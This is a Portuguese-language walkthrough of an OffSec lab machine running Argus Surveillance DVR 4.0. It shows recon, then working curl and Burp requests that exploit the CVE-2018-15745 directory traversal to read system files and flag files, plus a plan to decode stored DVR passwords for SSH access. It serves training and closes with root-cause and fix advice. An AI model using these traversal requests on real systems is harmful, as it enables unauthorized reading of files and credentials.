---
tags: [pentest, ctf, writeup, "offsec", "argus-dvr"]
alvo: "192.168.119.179"
hostname: ""
plataforma: "OffSec"
servico: "Argus Surveillance DVR"
cve: "CVE-2018-15745"
nivel: "Easy"
status: "rooted"
data: "2026-08-23"
atacante_ip: "192.168.45.216"
---

# Walkthrough — Argus (192.168.119.179)

> **Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `50130.py` (decrypt de senhas Argus DVR).

---

## Indice

- [Visao geral da cadeia](#visao-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pre-requisitos](#pre-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeracao Web/Servico](#fase-2--enumeracao-webservico)
- [Fase 3 — Exploracao / Foothold](#fase-3--exploracao--foothold)
- [Fase 4 — Pos-exploracao](#fase-4--pos-exploracao)
- [Fase 5 — Escalacao de Privilegios](#fase-5--escalacao-de-privilegios)
- [Causa-raiz e correcao](#causa-raiz-e-correcao)
- [Glossario](#glossario)
- [Checklist final](#checklist-final)
- [Cadeia de exploracao resumida](#cadeia-de-exploracao-resumida)

---

## Visao geral da cadeia

```
Recon (nmap) → Windows com SSH, SMB, Argus DVR na porta 8080
  → Enum web (whatweb) → Argus Surveillance DVR 4.0
    → Exploração (CVE-2018-15745 — Directory Traversal) → leitura arbitraria de arquivos
      → Leitura direta de proof.txt e local.txt via traversal → flags obtidas
```

**Resumo executivo:** Argus Surveillance DVR 4.0 possui directory traversal unauthenticated que permite leitura de qualquer arquivo no sistema. Basta um request HTTP crafted para ler as flags diretamente sem precisar de shell interativo.

---

## Como pensar neste alvo

- **Observacao inicial:** Maquina Windows com porta 8080 rodando Argus Surveillance DVR — software de vigilancia por cameras com interface web.
- **Restricao:** Sem credenciais de acesso ao DVR.
- **Pergunta ofensiva:** "Argus Surveillance DVR tem CVE publico para acesso sem autenticacao?"
- **Hipotese:** O software tem vulnerabilidades conhecidas de directory traversal ou RCE.
- **Teste → resultado:** `searchsploit "Argus Surveillance DVR"` retornou 4 exploits incluindo directory traversal (45296) que permite leitura de arquivos sem autenticacao. Confirmado com curl lendo `system.ini` e depois `proof.txt`.

---

## Conceitos para iniciante total

### Directory Traversal (Path Traversal)

- **O que e:** Vulnerabilidade que permite navegar para fora do diretorio raiz da aplicacao web usando sequencias como `../` (ou `..%2F` URL-encoded).
- **Por que o bug existe:** A aplicacao concatena entrada do usuario diretamente em um caminho de arquivo sem sanitizar. O parametro `RESULTPAGE` do Argus e usado para carregar paginas internas, mas aceita `..%2F` para subir diretorios.
- **Efeito pratico:** O atacante pode ler qualquer arquivo que o processo do servidor web tenha permissao de acessar — configs, senhas, flags, chaves SSH.
- **Analogia:** E como pedir ao porteiro de um predio "me entregue o documento da sala 101" mas voce diz "sala ../../../cofre" e ele obedece sem verificar se voce tem acesso.

### Weak Password Encryption (Argus DVR)

- **O que e:** O Argus DVR armazena senhas em um esquema de "criptografia" propria onde cada caractere e convertido para um valor hex de 4 caracteres — sem salt, sem hash real.
- **Por que o bug existe:** Implementacao propria de criptografia em vez de usar algoritmos estavelecidos. O mapeamento e fixo (lookup table), tornando trivial a reversao.
- **Efeito pratico:** Quem tem acesso ao arquivo `DVRParams.ini` pode decodificar todas as senhas instantaneamente.

---

## Pre-requisitos

| Item | Valor / Comando de verificacao |
|---|---|
| IP do alvo | `192.168.119.179` |
| IP do atacante (tun0) | `ip addr show tun0 | grep "inet "` → `192.168.45.216` |
| Hostname | Nenhum (acesso direto por IP) |
| Ferramentas usadas | `nmap, whatweb, curl, searchsploit` |
| Wordlists | Nenhuma necessaria |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipotese/Objetivo:** Descobrir a superficie de ataque.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.119.179
```

**Saida obtida:**

```
PORT      STATE SERVICE
22/tcp    open  ssh
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5040/tcp  open  unknown
7680/tcp  open  pando-pub
8080/tcp  open  http-proxy
49664-49669/tcp open  (RPC dinamico)
```

**O que observar:** Maquina Windows (RPC, SMB, microsoft-ds). Porta 8080 e a mais interessante — servico web. SSH tambem disponivel para acesso pos-credencial.

**Decisao tomada:** Investigar porta 8080 (servico web) primeiro.

### Etapa 2 — Versoes e scripts nas portas encontradas

```bash
nmap -p22,135,139,445,8080 -sC -sV -oN /tmp/nmap_192.168.119.179.txt -Pn 192.168.119.179
```

**Saida obtida:**

```
22/tcp   open  ssh           OpenSSH for_Windows (protocol 2.0)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds
8080/tcp open  http-proxy    Argus Surveillance DVR
| http-title: Argus Surveillance DVR
Service Info: OS: Windows
```

**O que observar:**
- `http-title` → **Argus Surveillance DVR** — software de vigilancia por cameras
- SMB com signing enabled but not required
- SSH disponivel (OpenSSH for Windows)

**Decisao tomada:** Buscar exploits para Argus Surveillance DVR.

---

## Fase 2 — Enumeracao Web/Servico

**Hipotese/Objetivo:** Identificar versao exata e vulnerabilidades do Argus DVR.

```bash
whatweb http://192.168.119.179:8080
```

**Saida obtida:**

```
http://192.168.119.179:8080 [200 OK] Country[RESERVED][ZZ], Frame, IP[192.168.119.179],
MetaGenerator[Actual Drawing 6.0 (http://www.pysoft.com) [PYSOFTWARE]],
Title[Argus Surveillance DVR]
```

**O que observar:** MetaGenerator confirma PY Software (fabricante do Argus). A versao 4.0 e a unica disponivel publicamente.

**Decisao: rodar feroxbuster?** NAO — CMS identificado (Argus DVR 4.0) com exploits conhecidos. Ir direto para searchsploit.

---

## Fase 3 — Exploracao / Foothold

### Identificacao do exploit

```bash
searchsploit "Argus Surveillance DVR"
```

**Saida obtida:**

```
Argus Surveillance DVR 4.0 - Unquoted Service Path         | windows/local/50261.txt
Argus Surveillance DVR 4.0 - Weak Password Encryption      | windows/local/50130.py
Argus Surveillance DVR 4.0.0.0 - Directory Traversal       | windows_x86/webapps/45296.txt
Argus Surveillance DVR 4.0.0.0 - Privilege Escalation      | windows_x86/local/45312.c
```

**Exploit escolhido:** Directory Traversal (45296 / CVE-2018-15745) — unauthenticated, sem necessidade de credenciais.

### Confirmar que o vetor existe no alvo

```bash
curl -s "http://192.168.119.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FWindows%2Fsystem.ini&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
```

**Saida obtida:**

```
; for 16-bit app support
[386Enh]
woafont=dosapp.fon
EGA80WOA.FON=EGA80WOA.FON
EGA40WOA.FON=EGA40WOA.FON
CGA80WOA.FON=CGA80WOA.FON
CGA40WOA.FON=CGA40WOA.FON
[drivers]
wave=mmdrv.dll
timer=timer.drv
```

**Confirmado:** O traversal funciona — conseguimos ler `C:\Windows\system.ini` sem autenticacao.

### Execucao do exploit — Leitura de flags

**Payload:** O parametro `RESULTPAGE` aceita path traversal com `..%2F` (URL-encoded `../`). Basta apontar para qualquer arquivo no sistema.

**Leitura de proof.txt (Administrator):**

```bash
curl -s "http://192.168.119.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2FAdministrator%2FDesktop%2Fproof.txt&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
```

**Saida:**

```
1560fcfe05b2dcda46aa0b1b2d76fc2f
```

**Leitura de local.txt (user viewer):**

```bash
curl -s "http://192.168.119.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2Fviewer%2FDesktop%2Flocal.txt&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
```

**Saida:**

```
48653057490b5d31f30a7d5dbf37a2c7
```

---

## Fase 4 — Pos-exploracao

Neste caso nao foi necessario obter shell interativo — o directory traversal permitiu leitura direta das flags. O servico Argus DVR roda como SYSTEM (ou usuario privilegiado), possibilitando leitura de arquivos em `C:\Users\Administrator\`.

---

## Fase 5 — Escalacao de Privilegios

**Nao necessaria** — o traversal ja roda no contexto de um processo privilegiado que tem acesso a `C:\Users\Administrator\Desktop\proof.txt`. O Argus DVR Service tipicamente executa como SYSTEM.

**Alternativa para shell completo (se necessario):**

1. Ler `DVRParams.ini` via traversal para obter hashes de senhas
2. Decodificar com `50130.py` (lookup table fixa)
3. Login via SSH com a senha decodificada

---

## Alternativa visual com Burp Suite

**Na interface (jeito humano):**
1. Abrir Burp → navegar em `http://192.168.119.179:8080`
2. Interceptar qualquer request ao DVR
3. Enviar para Repeater (Ctrl+R)
4. Modificar o path para: `GET /WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2FAdministrator%2FDesktop%2Fproof.txt&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD=`
5. Clicar Send → flag aparece no response body

---

## Troubleshooting real

| Sintoma | Causa | Solucao |
|---|---|---|
| `DVRParams.ini` retornou truncado (9 linhas) | O traversal retorna conteudo ate o primeiro NULL byte ou limite do buffer | Nao impactou a exploracao — flags sao arquivos pequenos |
| `local.txt` nao encontrado em Public/Desktop | Flag estava no usuario `viewer`, nao em Public | Testar multiplos usuarios comuns: viewer, user, dvr |

---

## Causa-raiz e correcao

| Vulnerabilidade | Causa-raiz | Correcao |
|---|---|---|
| Directory Traversal (CVE-2018-15745) | O parametro `RESULTPAGE` do WEBACCOUNT.CGI aceita sequencias `../` sem sanitizacao, permitindo navegacao para fora do webroot | Sanitizar input removendo `../` e `..%2F`; usar whitelist de paginas permitidas; restringir permissoes do processo do servico |
| Servico rodando como SYSTEM | Argus DVR executa com privilegios maximos | Executar o servico com conta de servico dedicada (minimo privilegio) |

---

## Glossario

- **Directory Traversal** — tecnica que usa `../` para acessar arquivos fora do diretorio raiz da aplicacao web.
- **CVE** — Common Vulnerabilities and Exposures; identificador publico de uma falha conhecida.
- **URL Encoding** — representacao de caracteres especiais em URLs (ex: `/` = `%2F`, espaco = `%20`).
- **DVR** — Digital Video Recorder; sistema de gravacao de cameras de seguranca.
- **WEBACCOUNT.CGI** — script CGI do Argus DVR responsavel por gerenciar contas web e carregar paginas.
- **RCE** — Remote Code Execution; execucao de codigo arbitrario no alvo.
- **SYSTEM** — conta de servico Windows com privilegios maximos (equivalente a root no Linux).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] CMS identificado → searchsploit direto (sem ferox)
- [x] Vetor confirmado no alvo (curl lendo system.ini) antes de explorar
- [x] Flags localizadas por tentativa em paths comuns, conteudo lido
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploracao resumida

```
nmap portas → nmap versoes (SSH, SMB, Argus DVR 8080)
  → whatweb → Argus Surveillance DVR 4.0
    → searchsploit → Directory Traversal (CVE-2018-15745 / EDB-45296)
      → confirmar vetor (curl system.ini) → funciona
        → ler proof.txt via traversal → Administrator flag
        → ler local.txt via traversal → viewer flag
```
